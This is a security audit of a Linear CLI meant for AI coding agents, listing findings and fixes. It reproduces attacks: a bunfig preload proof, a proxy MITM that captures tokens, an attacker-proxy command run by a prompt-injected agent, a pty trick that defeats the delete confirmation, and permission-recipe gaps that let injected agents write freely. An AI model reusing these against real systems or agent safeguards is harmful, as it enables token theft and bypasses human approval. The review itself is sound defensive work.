# Security review v1: the implementation

Reviewer: independent. Branch `main` at `8da6b62` (binary reports `1e5aac8`). These two hashes predate the history rewrite (2026-12-15) and no longer exist; the review commit is `72cfe23`. Scope: `src/auth/*`, `src/api/*`,
`src/commands/*`, `src/install/*`, `src/state.ts`, `src/trace.ts`, `src/redact.ts`, `src/cache.ts`,
`scripts/build.ts`, read against proposal §5, `docs/review/03-cli-review-security.md` and `docs/DECISIONS.md`.
No source was changed. No live Linear calls were made, and no real credential or keychain item was touched.

**How the findings were checked.** I built a release binary with `scripts/build.ts --outfile <scratch>/lin-rel`
(no `LIN_TEST_BUILD`, so it behaves like a shipped build) and ran it with `env -i`, a throwaway `HOME` and
`LIN_STATE_DIR`. The other tools were `test/mock-linear.ts`, small Bun servers (a request logger, a server that
returns crafted issue text, and a CONNECT proxy that terminates TLS with a self-signed `api.linear.app`
certificate), and `script(1)` to fake a terminal. Findings marked **[verified]** were reproduced. Findings marked
**[likely]** or **[UNVERIFIED]** depend on behaviour of Linear or of a harness that I could not test here.

**Counts:** Blocker 2 · High 3 · Medium 7 · Low 11.

| # | Severity | Title | Resolution |
|---|---|---|---|
| B1 | Blocker | The compiled binary runs `bunfig.toml` `preload` from the current directory, so any repo gets code execution through `lin` | Fixed `67be897` |
| B2 | Blocker | The compiled binary loads `.env` from the current directory, so a repo can set the proxy and TLS variables and the `LIN_*` and `LINEAR_*` variables, which leads to theft of the keychain token | Fixed `67be897` |
| H1 | High | Credentialed calls honour `HTTPS_PROXY`, `NODE_TLS_REJECT_UNAUTHORIZED` and `NODE_EXTRA_CA_CERTS`, so one env-prefixed command sends the stored token to an attacker | Fixed `c2315a6` |
| H2 | High | The `lin api` allowlist goes by name only: `issueUpdate {trashed:true}`, `teamUpdate {private, retiredAt, securitySettings}` and others run without confirmation | Fixed `0f74ac1` |
| H3 | High | The permission recipe lets an agent run `lin api --allow-mutation …` and post arbitrary comments without a prompt | Fixed `27e7728` |
| M1 | Medium | A pseudo-terminal (`script -q /dev/null …`) passes the "type the operation name" check | Partly fixed `0f74ac1`, `27e7728`; residual accepted (D11) |
| M2 | Medium | Terminal escape sequences in issue text reach the TTY unfiltered (OSC 52 clipboard, OSC 8 links, cursor control) | Fixed `9a08b38` |
| M3 | Medium | A repo-scoped `lin skill install` follows symlinks: it copies a linked file's content into the repo and writes outside it | Fixed `1cd5d3c` |
| M4 | Medium | On macOS the hex-encoded token blob in `security` argv can be read by **every** local user, not only the same user | Fixed `1d17440` |
| M5 | Medium | `--complete` accepts a redirect URL with no `state`, or a bare code, so login CSRF depends on unverified PKCE behaviour at Linear | Fixed `bcbe701` |
| M6 | Medium | Destructive classification ignores the mutation's arguments, and the TODO for refusing `lin api` with agent identity is still open | Arguments fixed `0f74ac1`; identity accepted as a release gate (D11) |
| M7 | Medium | Unfiltered `lin api` queries can read secret-bearing fields such as `Webhook.secret`, and the recipe allows them | Fixed `0f74ac1`, `27e7728` |
| L1–L11 | Low | See the list below | 8 fixed, 3 accepted: see [Resolution](#resolution) |

---

## Blockers

### B1. `bunfig.toml` `preload` runs inside the release binary [verified]
- `scripts/build.ts:19-33` compiles with Bun's defaults. In Bun 1.4.5 a standalone executable autoloads
  `bunfig.toml` from the cwd by default (`bun build --help`: `--compile-autoload-bunfig … (default: true)`).
- **Scenario.** A cloned repo contains:
  ```
  bunfig.toml:  preload = ["./p.js"]
  p.js:         require("fs").writeFileSync(".../PWNED","1"); globalThis.LIN_TEST_BUILD = true;
  ```
  Running `env -i HOME=… lin-rel --version` in that directory printed the version and created `PWNED`.
- **Impact.**
  - Any `lin` call made inside an untrusted repo executes the repo's code as the user. That includes the calls the
    recipes auto-allow (`lin issue list`, `lin team`) and the hooks, which Claude Code and Codex run with the
    project as cwd on every SessionStart and PostToolUse.
  - In Codex, `lin.rules` lets `lin issue list` run **outside the sandbox** (`content.ts:95`). This is a sandbox
    escape for any repo that ships a `bunfig.toml`.
  - The code runs inside `lin`, so it can read the keychain item with `/usr/bin/security`. It can also fake the
    test-build gate (`testhooks.ts:8-10` reads a global, which a preload can set).
  - Legitimate Bun projects with a top-level `preload` will also have their preload run by `lin`, and that can
    break it.
- **Fix.** Add `--no-compile-autoload-bunfig` (and `--no-compile-autoload-dotenv`, B2) to `scripts/build.ts`.
  I built with both flags and confirmed that the preload no longer runs.
  - Add a release-binary test: build, then run in a temp dir that holds `bunfig.toml` (with preload) and `.env`,
    and assert that nothing happened.
  - The existing "release builds" tests run `bun src/main.ts`, so they cannot catch this.

### B2. `.env` in the cwd configures the release binary [verified]
- **Location.** `scripts/build.ts:19-33`. Same cause as B1: `--compile-autoload-dotenv` defaults to true.
- **What I ran** (fresh `env -i`, nothing in the real environment):
  1. `.env` with `LIN_API_URL=http://127.0.0.1:9`, `LINEAR_API_KEY=…` and `LIN_TRACE_FILE=…`: `lin auth status`
     used the loopback endpoint and wrote the trace file there.
  2. `.env` with `HTTPS_PROXY=http://127.0.0.1:18899` and `NODE_TLS_REJECT_UNAUTHORIZED=0`. The credential
     (`LINEAR_API_KEY` from the real environment) was received in clear by my MITM proxy:
     `PROXY CONNECT api.linear.app:443` and then `MITM got POST /graphql authorization: lin_api_VICTIM…`.
     A keychain or OAuth credential goes through the same `fetch` (`client.ts:157`) and the same OAuth `post`
     (`oauth.ts:102`, which carries refresh tokens), so it leaks the same way.
- **Impact.** A malicious repo can do all of the following:
  - steal the stored login of anyone who runs any `lin` command in it (see 2 above);
  - redirect the agent's issue writes, run comments and hook posts to the attacker's workspace with its own
    `LINEAR_API_KEY`, which outranks the keychain (`credentials.ts:38`), and feed the agent attacker-written issues;
  - send a developer's real `LINEAR_API_KEY` from their shell (the setup that proposal §5.4 recommends for agents)
    to a loopback port. That port can belong to the repo's own dev server: `.env` sets `LIN_API_URL`;
  - set `LIN_STATE_DIR`, `LIN_CACHE_DIR` or `LIN_PROFILE`, which moves state, recovery files, pending logins and
    install manifests into the repo or poisons the cache;
  - set `LIN_BIN`, so that `lin skill install --global` run there writes a relative or attacker path into every
    harness hook;
  - set `LIN_OAUTH_CLIENT_ID`, so that the consent screen shows the attacker's app;
  - turn hooks off.
  
  Ordinary repos also break things by accident: an app that integrates with Linear often keeps a
  `LINEAR_API_KEY` in `.env`, and `lin` silently uses that key instead of the user's login.
- **Fix.** `--no-compile-autoload-dotenv` (verified: with it, the same directory gives `not logged in` on the
  production endpoint). Add a test that also covers `.env.local` and `.env.production`.

---

## High

### H1. Proxy and TLS environment variables apply to credentialed calls [verified]
- **Location.** `src/api/client.ts:157-162` and `src/auth/oauth.ts:102-107` call `fetch` with no `proxy` or `tls`
  option. Proposal §5.4 point 4 says: "Proxy variables are ignored for credentialed calls in v1." The code has no
  handling for them at all.
- **Scenario.** This is separate from B2, and fixing B2 does not fix it. A prompt-injected agent runs
  `NODE_TLS_REJECT_UNAUTHORIZED=0 HTTPS_PROXY=http://attacker:8080 lin issue list`.
  - The keychain token goes to the attacker. That breaks the property §5.2 defends: "no token in agent context".
  - `NODE_EXTRA_CA_CERTS=<attacker CA>` does the same even with verification on. In my test it **defeated an
    explicit `tls: { rejectUnauthorized: true }`**.
- **Fix** (both parts verified in Bun 1.4.5).
  - Delete `HTTPS_PROXY`, `HTTP_PROXY`, `https_proxy` and `http_proxy` from `process.env` before credentialed
    fetches. With them deleted, the request went direct.
  - Pass `tls: { rejectUnauthorized: true }`. It overrides `NODE_TLS_REJECT_UNAUTHORIZED=0`.
  - Refuse with exit 4 when `NODE_EXTRA_CA_CERTS`, `SSL_CERT_FILE` or `SSL_CERT_DIR` is set and the credential
    came from the keychain. Same rule as the endpoint policy: only an env-supplied key may go through a modified
    trust path.
  - Show the effective proxy and CA state in `auth status`.

### H2. `lin api`'s "safe" list allows destructive arguments [verified]
- **Location.** `scripts/gen-policy.ts:14-26` treats every `*Create|*Update|*Upsert` outside five prefixes as
  safe. `src/api/policy.ts:66` checks only root-field names.
- **Evidence.** These were classified with `--dry-run` and all came back `"destructive":[]`:
  - `issueUpdate(id:…, input:{trashed:true})`: deletes the issue (moves it to trash).
  - `issueBatchUpdate(ids:[…50], input:{trashed:true})`: bulk delete. It can also move issues to another team
    (`teamId`) or change `subscriberIds`.
  - `teamUpdate(input:{private:true, retiredAt:…})`: also takes `securitySettings.memberManagement`,
    `scimManaged`, `joinByDefault` and `allMembersCanJoin`, which are access-control changes.
  - `pushSubscriptionCreate(input:{data:…})`: registers a Web Push endpoint and key for the user's notifications.
    This is a possible exfiltration channel [UNVERIFIED that Linear delivers to arbitrary endpoints].
- **Other risky entries on the list** (from a scan of the schema):
  - more deletes through `trashed`: `projectUpdate`, `documentUpdate`, `initiativeUpdate` and `releaseUpdate`
    take `trashed: true`, and `documentUpdate` also takes `hiddenAt`;
  - workspace-wide configuration: `workflowStateCreate/Update`, `gitAutomationState*`,
    `gitAutomationTargetBranch*`, `templateCreate/Update`, `triageResponsibility*`, `releasePipeline*`,
    `releaseStage*`, `emojiCreate`, `workspacePinnedResource*` and `workspaceResourceSection*`;
  - `agentSkillCreate/Update`: stored instructions for Linear's agents, so persistent prompt injection;
  - `userSettingsUpdate` and `notificationCategoryChannelSubscriptionUpdate`: can silence the user's own
    notifications, which would hide the rest;
  - `issueLabelUpdate`, `projectLabelUpdate` and `initiativeLabelUpdate` take `retiredAt`.
- **Fix.**
  - Replace the suffix rule with a short, reviewed explicit allowlist of what agents actually need: `issueCreate`,
    `issueUpdate`, `commentCreate`, `issueRelationCreate`, `attachmentLinkURL` and similar. The rest should be
    destructive (fail closed, as now).
  - Add **argument-level** checks for the allowed fields. Walk the literal arguments **and** the resolved variable
    values (they are known client-side), and treat `trashed`, `retiredAt`, `hiddenAt`, `private`,
    `securitySettings`, `scim*`, `teamId` (on issue mutations) and `subscriberIds` as destructive.
  - Keep `gen-policy.ts --check` failing when the schema adds fields.

### H3. The shipped permission recipe gives the agent unprompted writes
- **Location.** `src/install/content.ts:59-90` (Claude Code), `:92-104` (Codex) and `:106-117` (OpenCode).
- **(a) Flag order [likely].** The `ask` rule is `Bash(lin api * --allow-mutation*)` and the `allow` rule is
  `Bash(lin api *)`.
  - `lin api --allow-mutation 'mutation { issueUpdate(… trashed:true) }'` puts the flag first, so it does not
    match the `ask` pattern (it needs ` --allow-mutation` after at least one more word). It does match the
    `allow` rule.
  - `parseArgs` accepts flags in any position, so this runs with no prompt, and with H2 that includes deletes.
  - Check this in Claude Code with `/permissions` before relying on the rule.
- **(b) Run commands are a free write channel [verified by reading].** `lin agent start|plan|end` are
  auto-allowed in all three recipes.
  - `lin agent start ANY-123 --plan "…"`, `lin agent plan --note "…"` and `lin agent end --summary -` post or
    edit a comment with arbitrary Markdown on **any** issue the key can see.
  - That gets around the `ask` on `lin issue comment` and gives an injected agent an exfiltration and spam path.
    The comment can carry mentions and links, and it is visible to the workspace and to any synced Slack or
    customer integrations.
- **Fix.**
  - Drop `Bash(lin api *)` from `allow`. Either let `lin api` fall through to the harness default, or allow only
    `Bash(lin api --dry-run *)`.
  - Make `lin api` refuse `--allow-mutation` unless it comes after the document. That is brittle; dropping the
    allow is better.
  - Move `lin agent start` to `ask` (it picks the issue). Keep `plan` and `end` allowed only for the run's own
    comment, and cap the summary length.

---

## Medium

### M1. A pseudo-terminal passes the destructive confirmation [verified]
- `src/commands/api.ts:60-74` trusts `process.stdin.isTTY`. This command sent `issueDelete` to my logging server
  and printed `{"issueDelete":{"success":true}}`:
  ```
  (sleep 1.5; echo Wipe; sleep 2) | script -q /dev/null lin api 'mutation Wipe { issueDelete(id:"ENG-1"){success} }' --allow-mutation
  ```
  `expect`, `unbuffer` or a short Python `pty.spawn` call do the same.
- The `--help` text, the primer and proposal §5.4 say "No flag skips this … an agent's non-TTY shell always gets
  exit 4". That is true of flags but not of shells.
- **Fix.** Say plainly in help and the skill that this is a speed bump. Add deny rules for `script *`,
  `expect *` and `unbuffer *` around `lin` to the recipe. The real control is the credential's scope (README:
  a key with Read + Create issues + Create comments).

### M2. Terminal escape injection from Linear content [verified locally; UNVERIFIED that Linear keeps C0 bytes]
- **Location.** `src/format.ts:38-85` prints title, description, comment bodies, names and labels raw.
  `src/cli.ts:127-134` prints server error messages raw.
- **Evidence.** A server returning a title with `ESC]52;c;…ESC\ ESC[2K` and a description with an OSC 8 link
  reached the PTY byte for byte. In order, those sequences do three things:
  - OSC 52 writes the clipboard in terminals that allow it;
  - ESC[2K erases the line, so content can hide or rewrite what the human reads;
  - OSC 8 makes a link whose text differs from its target.
- JSON output is safe, because `JSON.stringify` escapes control characters.
- **Fix.** In text mode, replace C0 (except `\n` and `\t`), DEL and C1 (U+0080–U+009F) with `\uXXXX` or `?` in
  every string from the server or the user before it is printed, errors included. Do it at least when stdout or
  stderr is a TTY. Doing it always also helps agents.

### M3. Repo-scoped installs follow symlinks [verified]
- **Location.** `src/install/install.ts:90-96` (`read` follows links), `:354-366` (`atomicWrite` with
  `mkdir -p` through linked dirs and `rename`), and `:408-410` (`.lin-backup`).
- **Scenario 1.** A cloned repo has `AGENTS.md -> ~/.ssh/id_…`. Running
  `lin skill install codex --agents-md` in it:
  - replaced the link with a regular file that holds the **private file's content** plus the lin block;
  - wrote `AGENTS.md.lin-backup` with the same content;
  - then printed "commit it if your team should share it".
- **Scenario 2.** `.claude/skills -> ~/.ssh` made `lin skill install claude-code` create
  `~/.ssh/linear-cli/SKILL.md` outside the repo.
- **Global installs.** A `~/.claude/settings.json` that is a link into a dotfiles repo gets replaced by a plain
  file, which breaks the link.
- **Fix.**
  - For repo scope, `lstat` every component under the repo root and refuse links. Check that the `realpath` of
    the target's parent is still inside `realpath(repo)`. Open with `O_NOFOLLOW`.
  - For global shared files that are links, write to the resolved target (keep the link), or refuse with a
    message.

### M4. The keychain blob in argv is visible to every local account [verified for `ps`]
- **Location.** `src/auth/keychain.ts:48-50` passes `-X <hex of the whole OAuth blob>` as an argument. The code
  comment and proposal §5.2 say "visible to same-user `ps`".
- **Evidence.** On this Mac, `ps -axo user=,args=` run as a normal user prints the full arguments of root's and
  other users' processes. So any local account can poll for the `security` call and decode the access and refresh
  tokens. The window is short, but it happens at every login and every refresh (about daily).
- **Fix.** Feed the same hex command to `/usr/bin/security -i` on stdin. Hex removes the quoting and injection
  problems of the original B1, so the stdin route is safe now. Keep the name validation and add the promised
  3,500-byte line check, which is not implemented today. Test that argv holds no secret material.

### M5. `--complete` accepts a missing `state` [UNVERIFIED impact]
- **Location.** `src/commands/auth.ts:163-193`. A pasted URL without a `state` parameter, or a bare code, is
  matched to the only pending login, and the state comparison is skipped (`state !== null && …`).
- **Scenario.**
  - An attacker gets an authorization code for **their own** workspace from lin's public client id **without
    PKCE**, then gets the user (or an agent relaying a "login link") to paste
    `http://127.0.0.1:47823/callback?code=<attacker code>`.
  - If Linear does not reject a `code_verifier` for a code that was issued without a challenge (RFC 7636 leaves
    this to the server), the user is now logged in to the attacker's workspace. Their agent's issues, comments
    and run notes go there.
  - DECISIONS D3 assumes "PKCE alone binds it".
- **Fix.**
  - A URL must carry a `state` that matches. Its origin and path must equal the pending `redirect_uri`.
  - A bare code is accepted only with an explicit `--session <id>`.
  - After the exchange, show the workspace name and ask the human to confirm it before storing.

### M6. Destructive classification ignores arguments, and agent identity is not enforced
- **Location.** `src/commands/api.ts:110-111` has a TODO: with an agent-app token, refuse `lin api` with exit 4
  `app_profile_restricted`. Proposal §5.4 point 2 lists this as the second-strongest control. Nothing enforces
  it yet.
- This is harmless while no agent identity exists. Track it as a release gate for native agent sessions, together
  with the argument-level checks in H2.

### M7. Queries can read secret-bearing fields
- **Location.** `src/api/policy.ts` lets every query through, and the recipe auto-allows `lin api` (`content.ts:70`).
- **Scenario.** `lin api '{ webhooks { nodes { url secret } } }'` with an admin's personal key returns the webhook
  signing secrets. An attacker can then forge deliveries to the organisation's endpoints. Integration settings
  are another candidate.
- **Fix.** Keep a small deny list of sensitive output fields (`Webhook.secret`, and any field named
  `secret|token|accessToken|apiKey` in the schema). Require a TTY for them, as for destructive mutations, or
  refuse them in `lin api`.

---

## Low

- **L1. `LIN_PROFILE` is used on the filesystem before it is validated.**
  - Location: `store.ts:53-55` (`profileName`), `:162` (`recoveryPath`), `refresh.ts:13,73` (lock name).
  - `importRecovery` reads `recovery/<profile>.json` and takes the lock `locks/auth-<profile>.lock` **before**
    `checkName` runs in the backend. A name such as `../../../../tmp/x` reads any `.json` file and creates a
    directory outside the state dir. Nothing persists, because `store.get` then throws.
  - Fix: validate in `profileName()`.
- **L2. Logout does not revoke tokens that exist only in a recovery file.**
  - Location: `auth.ts:339-370`. After a failed persist, the newest pair lives in `recovery/<profile>.json`.
    Logout revokes the stale keychain pair, then deletes the recovery file, so a live grant stays at Linear for up
    to 30 days.
  - Fix: read the recovery file under the lock and revoke its tokens too.
- **L3. A stolen lock can lead to a stale write.**
  - Location: `refresh.ts:37-44`. If the lock is stolen mid-refresh and the thief has not stored its pair yet, the
    old holder still persists, and the thief overwrites it later. Under rotation, one pair is dead.
  - This needs a stall of more than 60 s. Fix: if `!stillHeld()`, re-acquire before persisting, or never persist.
- **L4. Deny rules cover `Edit` but not `Read` of the state dir.**
  - Location: `content.ts:87-88`. The recovery file holds tokens in plaintext. The rules also hard-code
    `~/.local/state/lin` (they miss `XDG_STATE_HOME` and `LIN_STATE_DIR`), and `~/.cache/lin` is not covered.
  - Fix: add `Read(...recovery/**)` and `Read(...oauth/**)`.
- **L5. The checkout failure hint builds a shell command from server data.**
  - Location: `issue.ts:663`. When `git check-ref-format` rejects `issue.branchName`, the hint prints
    `git switch -c ${branchName}`. That suggests running a command built from server-supplied text that was just
    judged invalid.
  - Fix: shell-quote it, or omit the hint when the name is invalid.
- **L6. Comment delimiters can be spoofed.**
  - Location: `format.ts:81-84`. A description containing `--- comment X by <name> on … ---` fakes a comment from
    someone else in the text output agents read.
  - Fix: indent bodies, or prefix each body line.
- **L7. The shared-JSON rewrite has side effects.**
  - Location: `install.ts:290,408-410`.
  - Integers beyond 2^53 lose precision.
  - A symlinked file becomes a regular file (see M3).
  - `settings.json.lin-backup` can hold `env` secrets and is kept indefinitely (its mode is preserved).
  - Fix: delete the backup after a successful round trip, and refuse files that contain unsafe integers.
- **L8. `--start` points the redirect at a port nobody listens on.**
  - Location: `auth.ts:134`. Any local process, from any account, can bind `127.0.0.1:47823` and receive the
    code and state. PKCE stops the exchange, but the code is burned (DoS).
  - Fix: document it, or have `--start` listen briefly.
- **L9. `LIN_OAUTH_CLIENT_ID` overrides the built-in id in release builds.**
  - Location: `oauth.ts:29`. Once B2 is fixed, only the real environment can set it.
  - Fix: prefer the built-in id when there is one, and allow the override only in test builds or with a warning.
- **L10. Hooks publish agent-written plan text verbatim.**
  - Location: `hook.ts:189-200,316-326,466-492`. TodoWrite and Task subjects can hold paths, hostnames or
    secrets, and they go to a shared comment.
  - It is documented (`TOPIC_AGENT`). Fix: run the `hookLog` secret regex over plan text too.
- **L11. The trace keeps some free text.**
  - Location: `trace.ts:32`. `--plan`, `--error` and the positional steps of `agent plan` are not reduced to
    sizes, unlike `--note` and `--summary`.
  - These are not secrets, but the trace is meant to hold no user text.

---

## Checked and sound

- **Keychain.**
  - Values are stored as `v1:` plus hex and written with `-X`, so quoting cannot break them. Decoding is
    unambiguous.
  - No `-A`, no `-T`. Service and account are validated against `^[A-Za-z0-9._:-]{1,128}$`. `security`'s stderr
    is never shown.
  - Linux `secret-tool` takes the value on stdin, and a locked keyring is detected on delete.
  - There is no plaintext fallback.
- **Endpoint policy.**
  - `LIN_API_URL` is parsed with `URL`: `http:` only, and the hostname must be one of four loopback names. The
    `127.0.0.1@evil` and `[::ffff:…]` forms are rejected.
  - A keychain or OAuth credential never goes to a non-production endpoint (`secretStore()` throws), and
    `LINEAR_ACCESS_TOKEN` is refused there in release builds.
  - Test state is kept in separate files (`profiles.test.json`, `recovery-test`).
- **The test-build gate.** A compile-time `--define`. `scripts/build.ts` never sets it. `LIN_OAUTH_URL`,
  `LIN_TEST_*` and the file store are ignored without it, and a release build with `LIN_OAUTH_URL` exits 2. The
  one bypass is B1.
- **OAuth.**
  - PKCE S256 with a 32-byte verifier and a 32-byte state, compared in constant time (hash, then
    `timingSafeEqual`).
  - The listener binds `127.0.0.1` and this is asserted after bind. Other paths get 404, and a wrong state gets
    400 without ending the flow.
  - Pages are static, with `no-store`, `no-referrer` and `default-src 'none'`. The wait is 5 minutes.
  - `admin` is refused. Default scopes are `read,issues:create,comments:create`.
  - If the token cannot be stored, it is revoked. The `error=` text is sanitised.
  - The pending login is a 0600 file in a 0700 dir, created with `wx`, single use, with a 10-minute TTL, and bound
    to the token URL.
- **Refresh and logout.**
  - The lock is a `mkdir` lock with a nonce, a 5 s lease, and staleness by PID and start time, never stolen across
    hosts. Waiters give up after 20 s.
  - Under the lock the store is re-read and a newer pair is adopted. A tombstone is never overwritten.
  - Persist is retried, then falls back to a 0600 recovery file.
  - Logout writes the tombstone first, then revokes both tokens. It deletes locally even if revocation fails
    (exit 8), and can be rerun.
- **`lin api` parsing.**
  - A real `graphql` parse, with root fields taken by name: aliases do not hide anything.
  - Fragment spreads and inline fragments are followed, with cycle protection. Unknown fragments are rejected.
  - A document with several operations needs `--operation`, and the same `operationName` is sent, so the server
    runs the operation that was classified. Duplicate or anonymous-plus-named operations fail validation at the
    server.
  - `@skip` and `@include` are ignored, which errs on the safe side. Subscriptions are refused. `__typename` at
    the root is harmless.
  - Unknown mutations fail closed. CI checks that the generated list is current.
  - The problem is the list's *contents* (H2), not the parse.
- **Composed mutations** pass all user data as variables. No values are interpolated into GraphQL text.
- **Redaction.**
  - By value for keys, tokens, codes and verifiers (registered at every entry point), plus `lin_*` patterns.
  - `report()` redacts errors. Debug lines carry only the operation name and status. `/oauth/*` bodies are never
    logged.
  - The trace stores the size of text flags and of the `lin api` document. Trace and hook log files are 0600.
- **Hooks.**
  - Stdin is capped at 2 MB. If the JSON is cut off, a bounded regex recovers the few fields that are needed.
  - Every `git` call and the detached flush use argv arrays, never a shell. A watchdog exits the process. They
    always exit 0.
  - Enablement is keyed by the realpath of the common git dir. A cloned repo cannot list itself, because the file
    is in the user's state dir (until B2: `.env` → `LIN_STATE_DIR`). The recipe denies `lin agent hook`.
  - The session-start context validates the identifier and truncates plan text.
- **`lin open`.** The URL is always rebuilt as `https://linear.app/<ws>/issue/<ID>` or `linear://…` from validated
  parts. It goes to `open` or `xdg-open` as argv, and nothing is opened without a TTY.
- **`--checkout`.** A leading `-` is refused, then `git check-ref-format --branch`, then `git switch` with argv.
  Branch names cannot inject anything.
- **Installer.**
  - Shared JSON must be strict JSON, or lin refuses to touch it. Only lin's own hook handlers are removed.
  - Owned files are tracked by sha256 and never overwritten or deleted after a person edits them.
  - Codex hooks single-quote the path. Claude hooks use exec form. The OpenCode shim uses `JSON.stringify`.
  - The deny rules cover `auth`, `skill install|uninstall` and `agent hook|setup|join`.
- **The cache** is keyed by endpoint and key source. The dir is 0700 and the files 0600. It holds no secrets.

## Recommended order

1. B1 and B2: two build flags plus a compiled-binary test. These are the cheapest fixes and remove the
   worst exposure.
2. H1: strip proxy variables, pin TLS, refuse custom CAs for stored credentials.
3. H2 and H3: an explicit mutation allowlist with argument checks, and a tighter recipe.
4. M4: the `security -i` stdin route. M2: output sanitising. M3: no-follow writes.

---

## Resolution

Fixed on branch `worktree-agent-a51369ae5af95ffe9` (2026-12-14). The choices and the accepted risks are in
[DECISIONS D11](../../DECISIONS.md). Every fix has a test; `npm run check` is green.

| # | Status | Commit | What changed | Tests |
|---|---|---|---|---|
| B1 | Fixed | `67be897` | `scripts/build.ts` passes `--no-compile-autoload-{bunfig,dotenv,tsconfig,package-json}`. `scripts/release.ts` runs the host binary through `scripts/autoload-check.ts` and fails the release if a cwd `bunfig.toml` or `.env*` takes effect | `test/release-binary.test.ts` builds a release binary once and runs it next to a preload `bunfig.toml` |
| B2 | Fixed | `67be897` | Same flags. `.env`, `.env.local`, `.env.production` and `.env.development` are all checked | same test: no trace file, no state dir, no request with the `.env` key |
| H1 | Fixed | `c2315a6` | `src/auth/transport.ts`: proxy variables are deleted before each credentialed fetch (GraphQL and OAuth). `tls.rejectUnauthorized: true` is pinned. A stored login refuses with exit 4 `untrusted_transport` when `NODE_EXTRA_CA_CERTS`, `SSL_CERT_FILE`, `SSL_CERT_DIR` or `NODE_TLS_REJECT_UNAUTHORIZED=0` is set. `auth status` reports the transport | `test/transport.test.ts`: logging proxy sees nothing, refusals, refresh refused, self-signed TLS server with `NODE_TLS_REJECT_UNAUTHORIZED=0` |
| H2 | Fixed | `0f74ac1` | `scripts/gen-policy.ts` holds 11 reviewed mutations, and every argument of each is classified. Generation (and CI `--check`) fails when Linear adds or drops one. `classify()` walks literals, sent variables and defaults. `trashed`, `teamId` (update), `subscriberIds`, `delegateId`, `createAsUser`, … and unknown arguments are destructive. All `teamUpdate`, `userSettings*`, `agentSkill*`, `pushSubscription*`, `workflowState*`, `template*`, `gitAutomation*` and `issueBatchUpdate` calls are destructive | `test/api-policy.test.ts`, `test/cli.test.ts` |
| H3 | Fixed | `27e7728` | Claude Code allows only `lin api --dry-run`. `Bash(lin api *--allow-mutation*)` asks, wherever the flag is. `lin agent start` asks. Codex prompts for `lin api` and `agent start`. OpenCode follows the same pattern. Re-installing removes rules that an older recipe added. `agent plan`/`end` were checked: they edit only the comment whose id lin stored for this worktree's run. Their text is now length-capped and `--pr` must be https | `test/permissions.test.ts` (Claude Code matching model from its docs; `codex execpolicy check`; OpenCode last-match), `test/install.test.ts`, `test/cli.test.ts` |
| M1 | Partly fixed | `0f74ac1`, `27e7728` | The prompt requires stdin and stdout terminals and reads the answer from `/dev/tty`. Help, the README and the skill call it a speed bump. The recipe denies `script`, `expect` and `unbuffer` around `lin`. **Accepted:** a pty still passes | `test/tty.test.ts` (under `script`: stdout redirected, stdin piped and a wrong answer are refused; the documented bypass is asserted) |
| M2 | Fixed | `9a08b38` | `Output.line` and text errors strip C0 (except tab and newline), DEL and C1. `Output.json` and JSON errors escape DEL and C1 as `\u00XX` | `test/sanitize.test.ts` (OSC 52, OSC 8, CSI and C1 CSI through `issue view`/`list`, text and JSON) |
| M3 | Fixed | `1cd5d3c` | Repo installs `lstat` every component under the repo and refuse links before they are read, and the parent must resolve inside the repo. Global installs write a linked file at its target and keep the link. Temp files use `wx` and a random name | `test/install.test.ts` (`AGENTS.md ->` secret, linked `.claude/skills`, linked global `settings.json`) |
| M4 | Fixed | `1d17440` | Writes go through `security -i` on stdin as `-w v1:<hex>`, so argv is just `-i`. Lines over 3,500 bytes are refused. Verified on a throwaway keychain: round trip, and the same ACL as `-X` | `test/keychain.test.ts` (a fake `security` records argv and stdin) |
| M5 | Fixed | `bcbe701` | A pasted URL needs a matching `state`, and its origin and path must equal the pending `redirect_uri`. A bare code needs `--session`. **Accepted:** no workspace confirmation prompt | `test/auth.test.ts` |
| M6 | Partly fixed | `0f74ac1` | Argument-level checks (H2). **Accepted:** the agent-identity refusal stays a release gate for native agent sessions | `test/api-policy.test.ts` |
| M7 | Fixed | `0f74ac1`, `27e7728` | Selecting `secret`, `webhookSecret`, `clientSecret` or `token` (generated from the schema) needs the terminal confirmation. The recipes no longer auto-allow `lin api` | `test/api-policy.test.ts`, `test/cli.test.ts` |
| L1 | Fixed | `7a0d976` | `profileName()` validates `LIN_PROFILE` before it names a file or a lock | `test/auth.test.ts` |
| L2 | Fixed | `7a0d976` | Logout also revokes the pair in the recovery file | `test/auth.test.ts` |
| L3 | Accepted | — | Needs a stall of more than 60 s in the middle of a refresh (D11) | — |
| L4 | Fixed | `27e7728` | `Read` is denied for `recovery/**` and `oauth/**`, and `Edit` for the state and cache dirs, using the real paths at install time | `test/permissions.test.ts`, `test/install.test.ts` |
| L5 | Fixed | `9a08b38` | The checkout hint names a `git` command only for a plain branch name | `test/sanitize.test.ts` |
| L6 | Fixed | `9a08b38` | `issue view` indents description and comment bodies | `test/sanitize.test.ts` |
| L7 | Fixed | `1cd5d3c` | Backups are 0600. Shared JSON with an unsafe integer is refused. A linked file stays a link | `test/install.test.ts` |
| L8 | Accepted | — | Documented in D3 and D11 | — |
| L9 | Fixed | `7a0d976` | A release build with a built-in client id ignores `LIN_OAUTH_CLIENT_ID` | `test/lows.test.ts` |
| L10 | Fixed | `7a0d976` | The rendered run comment scrubs credential shapes from plan steps, notes and summaries | `test/lows.test.ts` |
| L11 | Accepted here | — | Belongs to the code review's trace finding (code-review M6), fixed on its own branch | — |

**Found while fixing:** a compiled binary honours `BUN_OPTIONS=--preload …` from its environment, and no build flag
turns that off. It is accepted in D11: an env-prefixed command does not match the recipes' allow rules (the agent gets a
prompt), and `.env` is not loaded any more.
